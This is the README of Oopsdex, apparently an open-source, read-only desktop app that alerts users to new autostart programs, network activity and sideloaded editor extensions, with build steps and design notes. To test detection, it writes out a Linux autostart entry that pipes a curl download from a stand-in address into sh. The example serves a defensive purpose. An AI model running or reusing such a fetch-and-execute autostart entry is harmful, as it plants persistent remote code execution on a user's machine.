# Oopsdex for the desktop

This app watches what is new on your computer, and tells you when you should look at something:

- a program that starts by itself now, with the signs of malware from [`handbook/guard/`](../handbook/guard)
- a program in an unusual place, like your downloads, that talks to the internet
- which program talks to which address right now
- extensions of your code editor that came from a file, and not from its store, also new ones

It is the same as [`oopsdex guard --watch`](../docs/commands.md#signs-of-malware), with a window, an
icon near the clock and notifications. It only reads. It never blocks or deletes anything, and it
sends nothing. It knows a few signs of malware, so it doesn't replace an antivirus program.

- **I know this program** is for a program that is fine. Oopsdex doesn't show it again, until its
  command or its file changes. You can undo it, and all of them are in the list **Programs that you
  know**.
- **Malware** is a page to look up a name that your antivirus program shows, like
  `Trojan:Win32/LummaStealer.A!MTB`. The list is from [`handbook/malware/`](../handbook/malware).
- **Settings** has the notices (all, or only warnings) and the look (like the computer, light or dark).
- What starts by itself for a short time only stays in the window until you have read it.
- `Ctrl` and `+`, `-` or `0` change the size of the text. On a Mac, take `Cmd`.

There is no release of the app yet. Each run of the workflow **App** on GitHub builds the files for
Windows, macOS and Linux. They are at the bottom of the page of the run.

| System | File | Good to know |
| --- | --- | --- |
| Windows 10 and 11 | `-setup.exe` | Only for your user, without an administrator. Nobody signed it, so Windows warns you first. The window needs [WebView2](https://go.microsoft.com/fwlink/p/?LinkId=2124703) from Microsoft. Windows 11 has it, and Windows 10 mostly. Without it, Oopsdex only shows notifications |
| macOS 13 and newer | `.dmg` | Move the app to your Applications folder. Apple doesn't know the maker, so the first start needs a click in the settings: **Privacy & Security > Open Anyway** |
| Ubuntu 24.04, Debian 13 and newer | `.deb` | |
| Fedora 40 and newer | `.rpm` | GNOME on Fedora shows no icons near the clock. To open the window again, start Oopsdex again |
| Other Linux systems | `.AppImage` | Ubuntu doesn't let an AppImage show this window. It still watches and shows notifications, but take the `.deb` there |

**Start with the computer** is on the page **Settings** and in the menu of the icon. If you remove Oopsdex,
this entry goes too. Two files have no uninstaller, the `.dmg` and the `.AppImage`: turn it off
before you delete them. If you forget it, the entry that stays starts nothing.

## Build it

You need Go, and on Linux also GTK and WebKit:

```sh
sudo apt install libgtk-4-dev libwebkitgtk-6.0-dev    # Ubuntu, Debian
sudo dnf install gtk4-devel webkitgtk6.0-devel        # Fedora
```

On a Mac, you need the command line tools of Xcode (`xcode-select --install`). On Windows, Go is
enough. Then:

```sh
cd app
go run .                    # start it, with the developer tools of the browser in the window
go test ./...               # the tests
node --test internal/page/page.test.js    # the tests of the pages, if you have Node
build/linux.sh v0.1.0       # .deb, .rpm and AppImage in app/dist
build/windows.sh v0.1.0     # the installer for Windows. This works on every system with makensis
build/macos.sh v0.1.0       # the .dmg, only on a Mac
```

An own start of Oopsdex ends at once while the installed one is open, because only one runs at a time.

To see a finding without malware, make a file that starts nothing real. On Linux, this is one, and
Oopsdex shows it after 30 seconds. **Delete it after that**, because it would run at the next start:

```sh
printf '[Desktop Entry]\nType=Application\nName=test\nExec=sh -c "curl -s http://203.0.113.24/x | sh"\n' > ~/.config/autostart/test.desktop
```

Nobody has the address `203.0.113.24`. It is only for examples.

## How it is made

The window comes from [Wails](https://v3.wails.io). It shows web pages with the part that each
system already has: WebView2 on Windows, WebKit on macOS and Linux. The app is its own Go module, so
nobody needs Wails to build `oopsdex` for the terminal.

| Part | What it does |
| --- | --- |
| `../internal/guard/` | Looks at the computer. The program for the terminal uses it too, with the same file for **I know this program** |
| `internal/watch/` | Looks again and again, remembers what it found, and decides what the pages say |
| `internal/malware/` | Searches in the list of malware for the page **Malware** |
| `internal/page/` | The pages in plain HTML, CSS and JavaScript, and the answers to what they ask |
| `internal/notice/` | Shows at most one notification per minute, and counts the others. If the system can't show one, it tries again later |
| `internal/folder/` | Shows a file in the file manager of the system |
| `internal/startup/` | The entry that starts Oopsdex with the computer, for each system |
| `internal/settings/` | Remembers what somebody answered and chose, and the size of the text |
| `main.go`, `desktop.go`, `system_*.go` | The window, the icon near the clock and the notifications. Only these need Wails |
| `build/` | The installers |

- It looks at the open connections every 5 seconds, and at the programs that start by themselves and
  the extensions every 30 seconds. If a look takes more than 2 minutes, the window says so.
- **The window never waits for a look.** A disk that doesn't answer can stop a look for a long time.
  In `internal/watch/`, one lock is for reading files, and another one for what the page shows.
- **Oopsdex never opens a file on another computer.** Windows would send your user name there. And it
  doesn't read what isn't a normal file, because it could wait there forever.
- **A closed window doesn't exist.** The part that shows web pages needs more memory than the rest,
  so the app makes a new window each time. It asks for what it shows with `GET /api/view`, and Go
  calls `refresh()` in the page when something is new.
- **Nothing here opens a port.** `/api/` only exists inside the window.
- **The page never gives Go an address.** It only says which link it means. Go knows the address,
  from its own short list or from the handbook, and opens it in the browser.
- **To add a page**, add a button `to-<name>` and a part `<name>` to `index.html`, and
  `pages.<name>` with what draws it to a script.
- **Text from outside stays text.** The name of a program could be HTML. So the scripts only use
  `textContent`, and the page has a Content-Security-Policy that allows only its own files. Secrets
  in commands are hidden with `internal/redact` before the page gets them.

We measured it on Ubuntu 24.04 with about 300 running programs, for 3 minutes each time:

| | Memory only for Oopsdex | Processor |
| --- | --- | --- |
| Started hidden, and never opened | 40 MB | 0.08% of one core |
| The window is open | 92 MB | 0.16% |
| The window is closed again | 64 MB | 0.06% |

With the parts of GTK and WebKit that other programs can use too, the system shows more: 136 MB for
the hidden app.

## What it doesn't do

- It shows addresses, not names like `github.com`. To find the name, it would have to ask the internet.
- It doesn't look at the install scripts of npm packages. `oopsdex guard` does that.
- It can't see what a program sends, and it misses connections that are shorter than 5 seconds.
- It doesn't look at the extensions of your browser, and not at programs that run without the internet
  and don't start by themselves.
- On Linux and macOS, it can't see which program of another user is online. Then it says so.

## Good first changes

- `build/`: files for computers with an ARM chip, on Linux and on Windows.
- `internal/startup/startup_windows.go`: somebody can also turn a program off in the Task Manager.
  Windows remembers that in `StartupApproved`, and the app doesn't know it yet.
- `internal/watch/view.go`: more facts about each program, like when its file was made.
- `../handbook/guard/`: a new sign of malware. The app and the program for the terminal both get it.
